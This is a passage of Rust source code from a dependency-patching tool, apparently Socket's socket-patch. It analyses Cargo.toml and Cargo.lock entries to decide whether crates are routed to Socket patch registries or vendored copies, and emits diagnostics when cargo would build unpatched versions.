            version: dep.version.clone(),
            source: dep.source.clone(),
            live: !dep.template || inherited.contains(&dep.key.as_str()),
        };
        decls.entry(dep.name.clone()).or_default().push(decl);
    }
    decls
}

/// The distinct values, in first-seen order.
fn distinct<T: PartialEq>(values: impl IntoIterator<Item = T>) -> Vec<T> {
    let mut out: Vec<T> = Vec::new();
    for value in values {
        if !out.contains(&value) {
            out.push(value);
        }
    }
    out
}

/// The distinct files among `decls`, in order, joined for a message.
fn decl_files<'a>(decls: impl IntoIterator<Item = &'a Decl>) -> String {
    distinct(decls.into_iter().map(|d| d.file.as_str())).join(", ")
}

/// Each of `decls` described ([`Decl::describe`]), joined for a message.
fn describe_all<'a>(decls: impl IntoIterator<Item = &'a Decl>, name: &str) -> String {
    decls
        .into_iter()
        .map(|d| d.describe(name))
        .collect::<Vec<_>>()
        .join(", and ")
}

/// One manifest dependency entry (see [`manifest_declarations`]).
struct DepEntry {
    /// The table key.
    key: String,
    /// The crate: `package = "…"` when renamed, else the key.
    name: String,
    registry: Option<String>,
    /// The `version` requirement (a bare string entry is one).
    version: Option<String>,
    source: DeclSource,
    /// A `[workspace.dependencies]` template.
    template: bool,
    /// A `workspace = true` inheritor (of the template keyed `key`).
    inherits: bool,
}

fn dependency_entries(doc: &DocumentMut) -> Vec<DepEntry> {
    let mut deps = Vec::new();
    let mut tables: Vec<(&dyn TableLike, bool)> = Vec::new();
    let root = doc.as_table();
    for kind in DEP_TABLES {
        tables.extend(
            root.get(kind)
                .and_then(Item::as_table_like)
                .map(|t| (t, false)),
        );
    }
    if let Some(ws) = root.get("workspace").and_then(Item::as_table_like) {
        tables.extend(
            ws.get("dependencies")
                .and_then(Item::as_table_like)
                .map(|t| (t, true)),
        );
    }
    if let Some(targets) = root.get("target").and_then(Item::as_table_like) {
        for (_, target) in targets.iter() {
            let Some(target) = target.as_table_like() else {
                continue;
            };
            for kind in DEP_TABLES {
                tables.extend(
                    target
                        .get(kind)
                        .and_then(Item::as_table_like)
                        .map(|t| (t, false)),
                );
            }
        }
    }
    for (table, template) in tables {
        for (key, item) in table.iter() {
            let dep = if let Some(version) = item.as_str() {
                DepEntry {
                    key: key.to_string(),
                    name: key.to_string(),
                    registry: None,
                    version: Some(version.to_string()),
                    source: DeclSource::Registry,
                    template,
                    inherits: false,
                }
            } else if let Some(entry) = item.as_table_like() {
                let field = |k: &str| entry.get(k).and_then(Item::as_str).map(str::to_string);
                let source = if entry.contains_key("git") {
                    DeclSource::Git(field("git").unwrap_or_default())
                } else if entry.contains_key("path") {
                    DeclSource::Path
                } else if let Some(url) = field("registry-index") {
                    DeclSource::RegistryIndex(url)
                } else {
                    DeclSource::Registry
                };
                DepEntry {
                    key: key.to_string(),
                    name: field("package").unwrap_or_else(|| key.to_string()),
                    registry: field("registry"),
                    version: field("version"),
                    source,
                    template,
                    inherits: !template
                        && entry.get("workspace").and_then(Item::as_bool) == Some(true),
                }
            } else {
                continue;
            };
            deps.push(dep);
        }
    }
    deps
}

// ── hosted ───────────────────────────────────────────────────────────────

/// The patch uuid a Cargo.lock `source` routes to, when it is a registry
/// source on a Socket patch server.
fn source_uuid(ctx: &DiscoverCtx<'_>, source: &str) -> Option<String> {
    if !is_registry_source(source) {
        return None; // git / path / local-registry sources are never ours
    }
    ctx.hosted_uuid(source.trim())
}

fn hosted_from_lock(
    ctx: &DiscoverCtx<'_>,
    lock: &Lock,
    manifests: &[(String, DocumentMut)],
    decls: Option<&Decls>,
    definitions: &BTreeMap<String, String>,
    out: &mut Discovery,
) {
    let manifests = ManifestTexts {
        docs: manifests,
        texts: std::cell::OnceCell::new(),
    };
    for pkg in lock.packages() {
        let Some(source) = pkg.source.as_deref() else {
            continue;
        };
        let Some(uuid) = source_uuid(ctx, source) else {
            continue;
        };
        let Some(purl) = simple_purl("cargo", &pkg.name, &pkg.version) else {
            out.diag(
                DIAG_REF_INVALID,
                CARGO_LOCK,
                format!(
                    "{CARGO_LOCK}: Socket-sourced package {:?}@{:?} has unsafe coordinates",
                    pkg.name, pkg.version
                ),
            );
            continue;
        };
        let reg = hosted_pin_name(&uuid);
        if let Some(index) = definitions.get(&reg) {
            if source_uuid(ctx, index).as_deref() != Some(uuid.as_str()) {
                out.diag(
                    DIAG_REF_INVALID,
                    CARGO_LOCK,
                    format!(
                        "{CARGO_LOCK}: {purl} resolves from Socket patch {uuid}, but the \
                         cargo config defines registry {reg} with a different index \
                         ({index}); not counted"
                    ),
                );
                continue;
            }
        }
        let locked_integrity = pkg
            .checksum
            .as_deref()
            .filter(|c| is_hex64_lower(c))
            .map(|c| LockIntegrity::Sha256Hex(c.to_string()));
        let lock_ref = PatchedRef::hosted(
            purl.clone(),
            uuid.clone(),
            CARGO_LOCK,
            Some(source),
            locked_integrity,
            true,
        );
        let regs: &[Decl] = decls
            .and_then(|d| d.get(&pkg.name))
            .map_or(&[], Vec::as_slice);
        // Some declaration names this patch's registry (even one a `path`,
        // `git` or `registry-index` overrides): Socket's wiring is present.
        // The lock ref stands when a declaration cargo honors routes this
        // version to the patch ([`Decl::routes`]), or when the other
        // declarations already withhold it ([`beside_the_pin`]). Otherwise
        // the name sits only where cargo does not act on it, and cargo
        // re-resolves the crate from the source its dependents declare.
        let naming: Vec<&Decl> = regs
            .iter()
            .filter(|d| d.registry.as_deref() == Some(reg.as_str()))
            .collect();
        if !naming.is_empty() {
            let routed = regs.iter().any(|d| d.routes(&uuid, &pkg.version));
            let withheld = beside_the_pin(ctx, lock, &manifests, pkg, &purl, &uuid, regs, out);
            if routed || withheld {
                out.push(lock_ref);
            } else {
                unrouted(
                    out,
                    lock_ref,
                    format!(
                        "the only registry = \"{reg}\" for {} (in {}) is one cargo does not \
                         apply to this version (a [patch] entry it ignores, a \
                         [workspace.dependencies] entry nothing inherits, a path or git source \
                         beside it, or a requirement that excludes {})",
                        pkg.name,
                        decl_files(naming),
                        pkg.version
                    ),
                );
            }
            continue;
        }
        if regs.is_empty() {
            // Declared by no manifest and routed by no `[patch]` entry (only
            // registry dependents declare the crate), or no usable root
            // manifest: nothing cargo reads sends it to the patch server.
            let why = if decls.is_some() {
                format!(
                    "no {CARGO_TOML} declares {} with registry = \"{reg}\" and no [patch] \
                     entry routes it there",
                    pkg.name
                )
            } else {
                format!(
                    "there is no readable {CARGO_TOML} beside it to route {} there",
                    pkg.name
                )
            };
            unrouted(out, lock_ref, why);
            continue;
        }
        // Pins to another Socket patch that may select this version; one
        // whose requirement excludes it (or a template nobody inherits) is
        // about another version, so it neither conflicts nor keeps the
        // stale entry.
        let others: Vec<(&str, String)> = regs
            .iter()
            .filter(|d| {
                d.live
                    && cargo_req_selects(d.version.as_deref(), &pkg.version, &[])
                        != CargoReqMatch::NotOurs
            })
            .filter_map(|d| Some((d.file.as_str(), d.pin()?)))
            .collect();
        if others.is_empty() {
            let files = decl_files(regs);
            let verb = if files.contains(", ") {
                "declare"
            } else {
                "declares"
            };
            out.diag(
                DIAG_REF_INVALID,
                CARGO_LOCK,
                format!(
                    "{CARGO_LOCK}: {purl} resolves from Socket patch {uuid}, but {files} \
                     {verb} {} without registry = \"{reg}\" — cargo re-resolves it from the \
                     declared source; not counted",
                    pkg.name
                ),
            );
            continue;
        }
        // A manifest routes the crate to a DIFFERENT Socket patch than the
        // lock pins: emit both wirings and let the CLI's conflict gate refuse
        // to pick one.
        out.push(lock_ref);
        for (file, other) in others {
            out.push(PatchedRef::hosted(
                purl.clone(),
                other,
                file,
                None,
                None,
                true,
            ));
        }
    }
}

/// Withhold `lock_ref`, a Socket-sourced lock entry that no declaration
/// cargo honors routes to its patch (`why`): cargo resolves a dependency
/// from the source its declaration names, so the next resolve takes the
/// crate from there and rewrites the entry (`--locked` fails instead). It
/// is never attested and wires no ledger claim, but the entry is still one
/// package version's pin in the lock, so it stays among the pins the
/// management commands unwind ([`Discovery::shadowed`]).
fn unrouted(out: &mut Discovery, lock_ref: PatchedRef, why: String) {
    out.diag(
        DIAG_REF_UNATTRIBUTABLE,
        CARGO_LOCK,
        format!(
            "{CARGO_LOCK}: {} resolves from Socket patch {}, but {why}: cargo re-resolves it \
             from the source its dependents declare (crates.io) and rewrites this entry, or \
             fails under --locked; not attested",
            lock_ref.purl, lock_ref.uuid
        ),
    );
    out.shadow(lock_ref);
}

/// The root and member manifests, and their texts as the hosted rewriter's
/// planner reads them, serialized once on first need.
struct ManifestTexts<'a> {
    docs: &'a [(String, DocumentMut)],
    texts: std::cell::OnceCell<Vec<(String, String)>>,
}

impl ManifestTexts<'_> {
    fn texts(&self) -> &[(String, String)] {
        self.texts.get_or_init(|| {
            self.docs
                .iter()
                .map(|(file, doc)| (file.clone(), doc.to_string()))
                .collect()
        })
    }
}

/// What one declaration of a crate means for its Socket-locked
/// `name@version` ([`route`]).
enum Route {
    /// Routes it to this Socket patch: its own `socket-patch-<uuid>`
    /// registry, or a `[patch]` entry's that redirects it.
    Pin(String),
    /// Cargo builds its own, unpatched copy for it, which may be this
    /// version: [`CargoReqMatch::Ours`] when only this locked version
    /// matches its requirement, [`CargoReqMatch::Ambiguous`] when another
    /// locked one does too.
    Unpinned(CargoReqMatch),
    /// Says nothing about this version: its requirement excludes it, it is
    /// a `[patch]` entry (a redirection, counted through the declarations
    /// it redirects), a template nobody inherits, or a malformed
    /// `socket-patch-*` name (diagnosed by [`unresolved_manifest_pins`]).
    Elsewhere,
}

/// Classify `d` for the locked `version` of its crate, `others` being the
/// other versions the lock holds of it and `patch_pins` the `[patch.<table>]`
/// Socket registry pins (table, uuid) cargo honors.
fn route(d: &Decl, patch_pins: &[(&str, String)], version: &str, others: &[String]) -> Route {
    if matches!(d.source, DeclSource::Patch(_)) || !d.live {
        return Route::Elsewhere;
    }
    let selects = cargo_req_selects(d.version.as_deref(), version, others);
    if selects == CargoReqMatch::NotOurs {
        return Route::Elsewhere;
    }
    if let Some(uuid) = d.pin() {
        return Route::Pin(uuid);
    }
    if d.source == DeclSource::Registry && d.socket_shaped() {
        return Route::Elsewhere;
    }
    match patch_pins.iter().find(|(table, _)| d.patched_by(table)) {
        Some((_, uuid)) => Route::Pin(uuid.clone()),
        None => Route::Unpinned(selects),
    }
}

/// The other declarations beside a lock entry pinned to Socket patch
/// `uuid` ([`route`] for each):
///
/// * one routed to ANOTHER Socket patch that may select this version is a
///   conflict: its wiring is emitted beside the lock ref, so the CLI's
///   conflict gate refuses to pick one;
/// * one cargo builds its own copy for (crates.io, another registry or
///   registry index, a path, git — including a `socket-patch-<uuid>`
///   registry a `path` / `git` / `registry-index` overrides) marks the ref
///   [`UnattestedKind::CargoUnpinnedDeclaration`]: cargo resolves each
///   source on its own, so that copy is unpatched and may be this very
///   version. The hosted rewriter pins every declaration, so this is a
///   partial revert or a hand edit. The ref stays (rollback, remove and
///   the ledgers still see the pin); the detail names the declarations and
///   whether a re-scan can pin them.
///
/// When the lock already holds a same-version copy from another source,
/// [`unpatched_twins`] withholds the ref and names that entry (#679), so
/// nothing is added here.
///
/// Returns whether the ref is withheld from attestation on these grounds:
/// a conflict pair, a mark, or that twin.
#[allow(clippy::too_many_arguments)]
fn beside_the_pin(
    ctx: &DiscoverCtx<'_>,
    lock: &Lock,
    manifests: &ManifestTexts<'_>,
    pkg: &LockedPackage,
    purl: &str,
    uuid: &str,
    regs: &[Decl],
    out: &mut Discovery,
) -> bool {
    let same_name = || lock.packages().iter().filter(|p| p.name == pkg.name);
    if same_version_foreign_entry(ctx, lock, &pkg.name, &pkg.version).is_some() {
        return true;
    }
    let others = distinct(
        same_name()
            .filter(|p| p.version != pkg.version)
            .map(|p| p.version.clone()),
    );
    // The patches the lock resolves the crate from.
    let locked_from: Vec<String> = same_name()
        .filter_map(|p| p.source.as_deref().and_then(|s| source_uuid(ctx, s)))
        .collect();
    let patch_pins: Vec<(&str, String)> = regs
        .iter()
        .filter_map(|d| match &d.source {
            DeclSource::Patch(table) if d.live => Some((table.as_str(), d.socket_uuid()?)),
            _ => None,
        })
        .collect();
    let mut unpinned: Vec<(&Decl, CargoReqMatch)> = Vec::new();
    let mut conflict = false;
    for d in regs {
        match route(d, &patch_pins, &pkg.version, &others) {
            // A patch the lock resolves the crate from at all is its own
            // ref (that registry serves only its own version, a separate,
            // patched package): no conflict.
            Route::Pin(other) if other != uuid && !locked_from.contains(&other) => {
                conflict = true;
                out.push(PatchedRef::hosted(
                    purl.to_string(),
                    other,
                    &d.file,
                    None,
                    None,
                    true,
                ));
            }
            Route::Unpinned(selects) => unpinned.push((d, selects)),
            Route::Pin(_) | Route::Elsewhere => {}
        }
    }
    let Some((first, _)) = unpinned.first() else {
        return conflict;
    };
    let declared = describe_all(unpinned.iter().map(|(d, _)| *d), &pkg.name);
    let (that, each) = if unpinned.len() == 1 {
        ("that declaration", "the crate declaring it")
    } else {
        ("those declarations", "each crate declaring one")
    };
    // What a re-scan can do: the hosted rewriter pins a crates.io
    // declaration whose requirement selects only the patched version among
    // the locked ones, and refuses every other kind.
    let refused: Vec<String> = unpinned
        .iter()
        .filter_map(|(d, selects)| {
            // `registry = "crates-io"` is crates.io itself, which the
            // rewriter re-pins like a declaration with no `registry` (#386).
            let registry = d.registry.as_deref().filter(|r| r.trim() != "crates-io");
            let why = match (&d.source, registry, selects) {
                (DeclSource::Registry, None, CargoReqMatch::Ours) => return None,
                (DeclSource::Registry, None, _) => {
                    let also: Vec<&str> = others
                        .iter()
                        .filter(|v| {
                            cargo_req_selects(d.version.as_deref(), v, &[])
                                != CargoReqMatch::NotOurs
                        })
                        .map(String::as_str)
                        .collect();
                    format!(
                        "its requirement also matches {} {} locked beside it",
                        pkg.name,
                        also.join(", ")
                    )
                }
                (DeclSource::Registry | DeclSource::RegistryIndex(_), ..) => {
                    "it names another registry".to_string()
                }
                _ => "it builds a path or git source".to_string(),
            };
            Some(format!("{}'s declaration ({why})", d.file))
        })
        .collect();
    // Every declaration may pass on its own and the rewriter still refuse the
    // dependency over another one (the pin's own requirement matching another
    // locked version, a `path` template nobody inherits): it skips the whole
    // dependency on the first refusal, so ask its planner, dry, over the same
    // manifests.
    let planner_refusal = || {
        crate::patch::redirect::plan_cargo_tomls(
            manifests.texts(),
            &pkg.name,
            &pkg.version,
            &others,
            &hosted_pin_name(uuid),
        )
        .err()
    };
    let remedy = if !refused.is_empty() {
        format!(
            "`socket-patch scan` cannot pin {}, so change that declaration or roll the \
             patch back",
            refused.join(", or ")
        )
    } else if let Some((file, why)) = planner_refusal() {
        format!(
            "`socket-patch scan` cannot pin {} ({file}: {why}), so change that declaration \
             or roll the patch back",
            pkg.name
        )
    } else {
        "re-run `socket-patch scan` to pin it too".to_string()
    };
    out.unattested(
        purl,
        uuid,
        &first.file,
        format!(
            "{declared}, not registry \"{}\": cargo resolves {that} as a separate \
             package, so {each} builds an unpatched {} that the requirement allows to be \
             {}; {remedy}",
            hosted_pin_name(uuid),
            pkg.name,
            pkg.version
        ),
        UnattestedKind::CargoUnpinnedDeclaration,
    );
    true
}

/// Record every lock block that resolves a Socket-hosted crate's
/// `name@version` from another source ([`Discovery::unpatched_copy`]).
/// Cargo never unifies packages of different sources, so a dependency that
/// locks its own crates.io (or git) copy beside the hosted pin, typically
/// one added after the scan (#679), compiles that copy unpatched. The hosted
/// ref is then withheld from attestation, though rollback / remove still
/// unwind it. A re-scan cannot rewire the other copy (the rewriter refuses
/// a crate a transitive dependent resolves from crates.io,
/// `redirect_cargo_transitive_dependents`), so it is a shadow, not a
/// rewirable ref.
fn unpatched_twins(ctx: &DiscoverCtx<'_>, lock: &Lock, out: &mut Discovery) {
    let packages = lock.packages();
    let hosted: Vec<&LockedPackage> = packages
        .iter()
        .filter(|p| {
            p.source
                .as_deref()
                .is_some_and(|s| source_uuid(ctx, s).is_some())
        })
        .collect();
    if hosted.is_empty() {
        return;
    }
    for pkg in packages {
        let Some(source) = pkg.source.as_deref() else {
            // A sourceless block is a workspace member, a path dependency or
            // a vendored copy (tagged, so another version): not this crate.
            continue;
        };
        if source_uuid(ctx, source).is_some()
            || !hosted
                .iter()
                .any(|h| h.name == pkg.name && h.version == pkg.version)
        {
            continue;
        }
        out.unpatched_copy(
            CARGO_LOCK,
            simple_purl("cargo", &pkg.name, &pkg.version),
            &format!("{} {} ({source})", pkg.name, pkg.version),
            &format!(
                "resolves the same crate version from another source, which cargo builds \
                 beside the Socket copy for the dependents that lock it (`cargo tree -i \
                 {}` lists them)",
                lock_entry_spec(source, &pkg.name, &pkg.version)
            ),
        );
    }
}

/// Diagnose `Cargo.toml` Socket-registry pins no lock entry turns into a ref
/// (no exact version to attest), and malformed `socket-patch-*` names. One
/// diagnostic per crate and patch, naming every manifest that pins it.
///
/// With NO `Cargo.lock` at all (a library that gitignores it; `rewrite_cargo`
/// supports that state — `LockCommit::Absent` — and writes only the pin and
/// the registry definition) a pin is still live wiring for the crate: no
/// declaration routes it to another Socket registry, the project config
/// defines that registry on the Socket host for the same `U`, and that
/// registry serves only the patched version. It is recorded as ONE
/// [`UnlockedPin`] per crate and patch, carrying the pinning declarations'
/// version requirements (from the root and every member) and, as
/// `excluded_reqs`, those of the declarations without a pin: the rewriter
/// leaves a declaration alone only when its requirement excludes the
/// patched version, so a redirect-ledger record stays live
/// ([`Discovery::hosted_claim`]) when its exact version satisfies every
/// pinned requirement and no unpinned one. An unpinned declaration with no
/// version requirement (git, path) may resolve any version: no pin. It is
/// still not a ref (no version to attest on its own).
fn unresolved_manifest_pins(
    ctx: &DiscoverCtx<'_>,
    lock: &Lock,
    decls: &Decls,
    definitions: &BTreeMap<String, String>,
    out: &mut Discovery,
) {
    for (name, regs) in decls {
        let malformed = distinct(
            regs.iter()
                .filter(|d| d.socket_shaped() && d.socket_uuid().is_none())
                .map(|d| (d.file.as_str(), d.registry.as_deref().unwrap_or_default())),
        );
        // Classified like a locked pin ([`route`]): only a live [`Decl::pin`]
        // pins.
        let live: Vec<&Decl> = regs.iter().filter(|d| d.live).collect();
        let uuids = distinct(live.iter().filter_map(|d| d.pin()));
        for (file, reg) in malformed {
            out.diag(
                DIAG_REF_INVALID,
                file,
                format!(
                    "{file}: {name} is pinned to registry {reg:?}, which is not a \
                     socket-patch-<uuid> name"
                ),
            );
        }
        // A well-formed Socket registry that pins nothing: say so, since the
        // file reads like wiring.
        let ineffective = distinct(
            regs.iter()
                .filter(|d| d.socket_uuid().is_some() && (d.pin().is_none() || !d.live))
                .map(|d| {
                    let why = if d.live {
                        format!(
                            "cargo builds it from {}, whatever `registry` says",
                            d.origin()
                        )
                    } else if matches!(d.source, DeclSource::Patch(_)) {
                        "cargo ignores that `[patch]` entry (a crates.io URL table or the project \
                         config replaces it)"
                            .to_string()
                    } else {
                        "no manifest inherits that `[workspace.dependencies]` entry".to_string()
                    };
                    (d.file.as_str(), why)
                }),
        );
        for (file, why) in ineffective {
            out.diag(
                DIAG_REF_INVALID,
                file,
                format!("{file}: {name}'s Socket patch registry pins nothing there: {why}"),
            );
        }
        if uuids.is_empty() {
            continue;
        }
        // Patches the lock resolves the crate from, and those a ref
        // already carries (the lock's, or a conflict pair beside it).
        let locked_from: Vec<String> = lock
            .packages()
            .iter()
            .filter(|p| p.name == *name)
            .filter_map(|p| p.source.as_deref().and_then(|s| source_uuid(ctx, s)))
            .collect();
        // Whether the lock also resolves the crate from a non-Socket source
        // (or a path): then "only from other Socket patches" is not what it
        // says.
        let locked_elsewhere = lock.packages().iter().any(|p| {
            p.name == *name
                && p.source
                    .as_deref()
                    .is_none_or(|s| source_uuid(ctx, s).is_none())
        });
        let carried = |uuid: &str| {
            locked_from.iter().any(|u| u == uuid)
                || out.refs.iter().any(|r| {
                    r.uuid == uuid
                        && crate::utils::purl::purl_parts(&r.purl)
                            .is_some_and(|(ty, n, _)| ty == "cargo" && n == *name)
                })
        };
        let uuids: Vec<String> = uuids.into_iter().filter(|u| !carried(u)).collect();
        for uuid in &uuids {
            let pinning: Vec<&Decl> = live
                .iter()
                .copied()
                .filter(|d| d.pin().as_deref() == Some(uuid.as_str()))
                .collect();
            let reg = pinning[0].registry.as_deref().unwrap_or_default();
            let file = pinning[0].file.as_str();
            let why = match lock {
                Lock::Unparseable => continue, // already diagnosed
                Lock::Absent => {
                    // Another Socket registry (or a malformed one) for the
                    // same crate is a conflict, never a pin.
                    let only_this_patch = live
                        .iter()
                        .filter(|d| {
                            d.socket_shaped()
                                && matches!(d.source, DeclSource::Registry | DeclSource::Patch(_))
                        })
                        .all(|d| d.pin().as_deref() == Some(uuid.as_str()));
                    let defined_here = definitions
                        .get(reg)
                        .and_then(|index| source_uuid(ctx, index))
                        .is_some_and(|u| u == *uuid);
                    let version_reqs = distinct(pinning.iter().filter_map(|d| d.version.clone()));
                    // Every live dependency declaration this patch does
                    // not pin (a `path` / `git` / `registry-index` one
                    // beside a `socket-patch-` registry included); `None`
                    // when one carries no requirement: it may resolve any
                    // version.
                    let excluded_reqs: Option<Vec<String>> = live
                        .iter()
                        .filter(|d| !matches!(d.source, DeclSource::Patch(_)) && d.pin().is_none())
                        .map(|d| d.version.clone())
                        .collect();
                    if let (true, true, false, Some(excluded_reqs)) = (
                        only_this_patch,
                        defined_here,
                        version_reqs.is_empty(),
                        excluded_reqs,
                    ) {
                        let excluded_reqs = distinct(excluded_reqs);
                        out.unlocked_pin(UnlockedPin {
                            ecosystem: "cargo".to_string(),
                            name: name.clone(),
                            uuid: uuid.clone(),
                            file: file.into(),
                            version_reqs,
                            excluded_reqs,
                            index_url: definitions.get(reg).cloned(),
                        });
                    }
                    format!("there is no {CARGO_LOCK} to fix its version")
                }
                Lock::Parsed { .. } if !locked_from.is_empty() && !locked_elsewhere => format!(
                    "{CARGO_LOCK} resolves it only from other Socket patches, at versions \
                     this pin's requirement excludes (a stale lock: the next build \
                     re-resolves this declaration)"
                ),
                Lock::Parsed { .. } => format!(
                    "{CARGO_LOCK} does not resolve it from a Socket patch server (a stale \
                     lock, or a patch server outside the allowlist — see \
                     --patch-server-url)"
                ),
            };
            let files = decl_files(pinning.iter().copied());
            out.diag(
                DIAG_REF_UNATTRIBUTABLE,
                file,
                format!("{files}: {name} is pinned to Socket patch {uuid}, but {why}"),
            );
        }
    }
}

// ── vendored ─────────────────────────────────────────────────────────────

/// A `[patch]` path spelled for comparison (separators, `./` segments and
/// a trailing slash ignored).
fn same_path_key(path: &str) -> String {
    path.replace('\\', "/")
        .split('/')
        .filter(|s| !s.is_empty() && *s != ".")
        .collect::<Vec<_>>()
        .join("/")
}

/// The Socket version tag of a wired copy's own `Cargo.toml`.
enum CopyTag {
    /// No copy manifest on disk (the copy is missing: verification says so).
    Absent,
    /// Untagged: a copy vendored before tagged versions.
    Untagged,
    Tagged(String),
    /// Present but unreadable: treated as tagged (fail-closed — an untagged
    /// lock entry then never counts).
    Unreadable,
}

/// Read the tag of the copy at root-relative `artifact_rel` (the only
/// identity its manifest can mention is the uuid its `[patch]` path already
/// names).
async fn copy_tag(ctx: &DiscoverCtx<'_>, artifact_rel: &str, out: &mut Discovery) -> CopyTag {
    let rel = format!("{artifact_rel}/{CARGO_TOML}");
    if !ctx.exists(&rel).await {
        return CopyTag::Absent;
    }
    match ctx.read_text(&rel, out).await {
        Some(text) => match cargo_tag::manifest_tag_uuid(&text) {
            Some(uuid) => CopyTag::Tagged(uuid),
            None => CopyTag::Untagged,
        },
        None => CopyTag::Unreadable,
    }
}

/// One `[patch.<table>]` entry that points at a Socket copy.
#[derive(Debug, Clone)]
struct WiredCopy {
    table: String,
    key: String,
    path: String,
    vref: VendorRef,
}

/// Every Socket copy a file's `[patch]` tables point at.
fn socket_copies(doc: &DocumentMut) -> Vec<WiredCopy> {
    patch_entries(doc)
        .into_iter()
        .filter_map(|e| {
            let path = e.path?;
            let vref = vendor_ref(path).filter(|v| v.eco == "cargo")?;
            Some(WiredCopy {
                table: e.source.to_string(),
                key: e.key.to_string(),
                path: path.to_string(),
                vref,
            })
        })
        .collect()
}

/// Why cargo ignores a root-manifest `[patch]` entry, if it does: a
/// `[patch."<crates.io URL>"]` table replaces `[patch.crates-io]`
/// wholesale, and a project-config `[patch]` item for the same source and
/// key replaces the manifest's (unless both wire the same path, the
/// half-migrated shape attested through the config). Config entries are
/// never shadowed.
struct Shadow {
    /// The manifest's `[patch."<crates.io URL>"]` table keys.
    aliases: Vec<String>,
    /// The config's `[patch]` items.
    config_keys: Vec<ConfigPatchItem>,
    /// The config's `[registries.<name>] index` values: a `[patch.<name>]`
    /// table patches the same source as `[patch."<index>"]`.
    registries: BTreeMap<String, String>,
}

/// The project config's `[registries.<name>] index` values, by name. A
/// registry the user's own cargo config or the environment defines is not
/// among them.
fn config_registries(config: Option<&(&'static str, DocumentMut)>) -> BTreeMap<String, String> {
    config
        .and_then(|(_, doc)| doc.get("registries"))
        .and_then(toml_edit::Item::as_table_like)
        .into_iter()
        .flat_map(|t| t.iter())
        .filter_map(|(name, item)| {
            let index = item.as_table_like()?.get("index")?.as_str()?;
            Some((name.to_string(), index.to_string()))
        })
        .collect()
}

/// One config `[patch]` item as [`Shadow`] compares it: (file, source
/// table, key, path, registry).
type ConfigPatchItem = (&'static str, String, String, Option<String>, Option<String>);

/// A `[patch.<source>]` table name, a `registry-index` or a lock `source`
/// as cargo's `CanonicalUrl` spells it, for comparison: a URL's host case,
/// a trailing `/` or `.git` and a GitHub path's case ignored, a lock's
/// `registry+` prefix dropped, `sparse+` kept (another source); a registry
/// name verbatim.
fn patch_source_key(source: &str) -> String {
    let t = source.trim();
    // A sparse index keeps its `sparse+` (another cargo source than the git
    // index at the same URL); only the host case and a trailing `/` differ.
    let key = if let Some(rest) = t.strip_prefix("sparse+") {
        lower_host(rest).map(|url| format!("sparse+{}", url.trim_end_matches('/')))
    } else if t.contains("://") {
        git_key(t.strip_prefix("registry+").unwrap_or(t))
    } else {
        None
    };
    key.unwrap_or_else(|| t.to_string())
}

/// Whether two `[patch.<source>]` table names patch the same source:
/// crates.io under any spelling, else the same name or URL
/// ([`patch_source_key`]).
fn same_patch_source(a: &str, b: &str) -> bool {
    if is_crates_io_patch_table(a) || is_crates_io_patch_table(b) {
        return is_crates_io_patch_table(a) && is_crates_io_patch_table(b);
    }
    patch_source_key(a) == patch_source_key(b)
}

impl Shadow {
    fn new(manifest: &DocumentMut, config: Option<&(&'static str, DocumentMut)>) -> Self {
        let config_keys = config
            .into_iter()
            .flat_map(|(file, doc)| {
                patch_entries(doc).into_iter().map(move |e| {
                    (
                        *file,
                        e.source.to_string(),
                        e.key.to_string(),
                        e.path.map(same_path_key),
                        e.registry.map(|r| r.trim().to_string()),
                    )
                })
            })
            .collect();
        Shadow {
            aliases: crates_io_url_alias_tables(manifest),
            config_keys,
            registries: config_registries(config),
        }
    }

    /// `table`, a registry name resolved to its configured index URL.
    fn resolved<'s>(&'s self, table: &'s str) -> &'s str {
        self.registries
            .get(table.trim())
            .map_or(table, String::as_str)
    }

    /// Why cargo ignores the manifest's `[patch.<table>]` item `key`
    /// (wiring `path`, or Socket registry `registry`), if it does.
    fn why(
        &self,
        table: &str,
        key: &str,
        path: Option<&str>,
        registry: Option<&str>,
    ) -> Option<String> {
        if let (true, Some(alias)) = (table == "crates-io", self.aliases.first()) {
            return Some(format!(
                "the `[patch.\"{alias}\"]` table replaces `[patch.crates-io]` in cargo"
            ));
        }
        // Only identical wiring is the same: the same path, or the same
        // registry for path-less items. Two path-less items otherwise (a
        // registry pin and a git fork, say) are not.
        let own = path.map(same_path_key);
        let own_reg = registry.map(str::trim);
        let same_wiring = |p: &Option<String>, r: &Option<String>| match (&own, own_reg) {
            (Some(_), _) => *p == own,
            (None, Some(reg)) => p.is_none() && r.as_deref() == Some(reg),
            (None, None) => false,
        };
        self.config_keys
            .iter()
            .find(|(_, src, k, p, r)| {
                k == key
                    && same_patch_source(self.resolved(src), self.resolved(table))
                    && !same_wiring(p, r)
            })
            .map(|(file, _, k, _, _)| {
                format!("{file} redefines `[patch]` key `{k}`, which replaces it in cargo")
            })
    }
}

/// What a vendored copy is weighed against for copies its `[patch]` wiring
/// does not redirect ([`patch_bypassed`]).
struct Bypass<'a> {
    lock: &'a Lock,
    /// Every declaration in the root and member manifests (`None`: no
    /// usable root manifest).
    decls: Option<&'a Decls>,
    /// The `[patch]` entries pointing at a Socket copy that cargo honors
    /// (a shadowed manifest entry redirects nothing).
    wired: &'a [WiredCopy],
    /// The project config's `[registries.<name>] index` values:
    /// `[patch.<name>]` redirects the entries locked from that index.
    registries: &'a BTreeMap<String, String>,
}

/// Mark the vendored ref `purl` (the copy `vref` of `name`@`version`)
/// [`UnattestedKind::CargoPatchBypassed`] when the build may also compile
/// a copy of that version its wiring does not reach. A `[patch.<table>]`
/// entry replaces the crate only in declarations from `<table>` (v5
/// `vendor` writes `[patch.crates-io]`), so either of these builds
/// unpatched bytes:
///
/// * a declaration (the root's or a workspace member's) that [`route`]
///   finds [`Route::Unpinned`] against the honored entries pointing at
///   this copy — the classifier hosted pins use, with this copy's tables
///   as the pins: a live dependency that may select `version` from a
///   source no such table redirects (another registry, a
///   `registry-index`, git, or crates.io when the copy is wired for
///   another source only). A path declaration (the user's own fork) is
///   left alone, as the lock's copy claim leaves its sourceless entry
///   alone; a `socket-patch-*` registry dependency is hosted wiring;
/// * a `Cargo.lock` entry of `name` at exactly `version` with a non-Socket
///   source: that copy is already locked beside the vendored one.
///
/// The detail ends with the remedy for its evidence. The ref stays
/// (rollback, remove and the ledgers still see the wiring), but nothing
/// attests it.
fn patch_bypassed(
    ctx: &DiscoverCtx<'_>,
    bypass: &Bypass<'_>,
    vref: &VendorRef,
    name: &str,
    version: &str,
    purl: &str,
    out: &mut Discovery,
) {
    let pins: Vec<(&str, String)> = bypass
        .wired
        .iter()
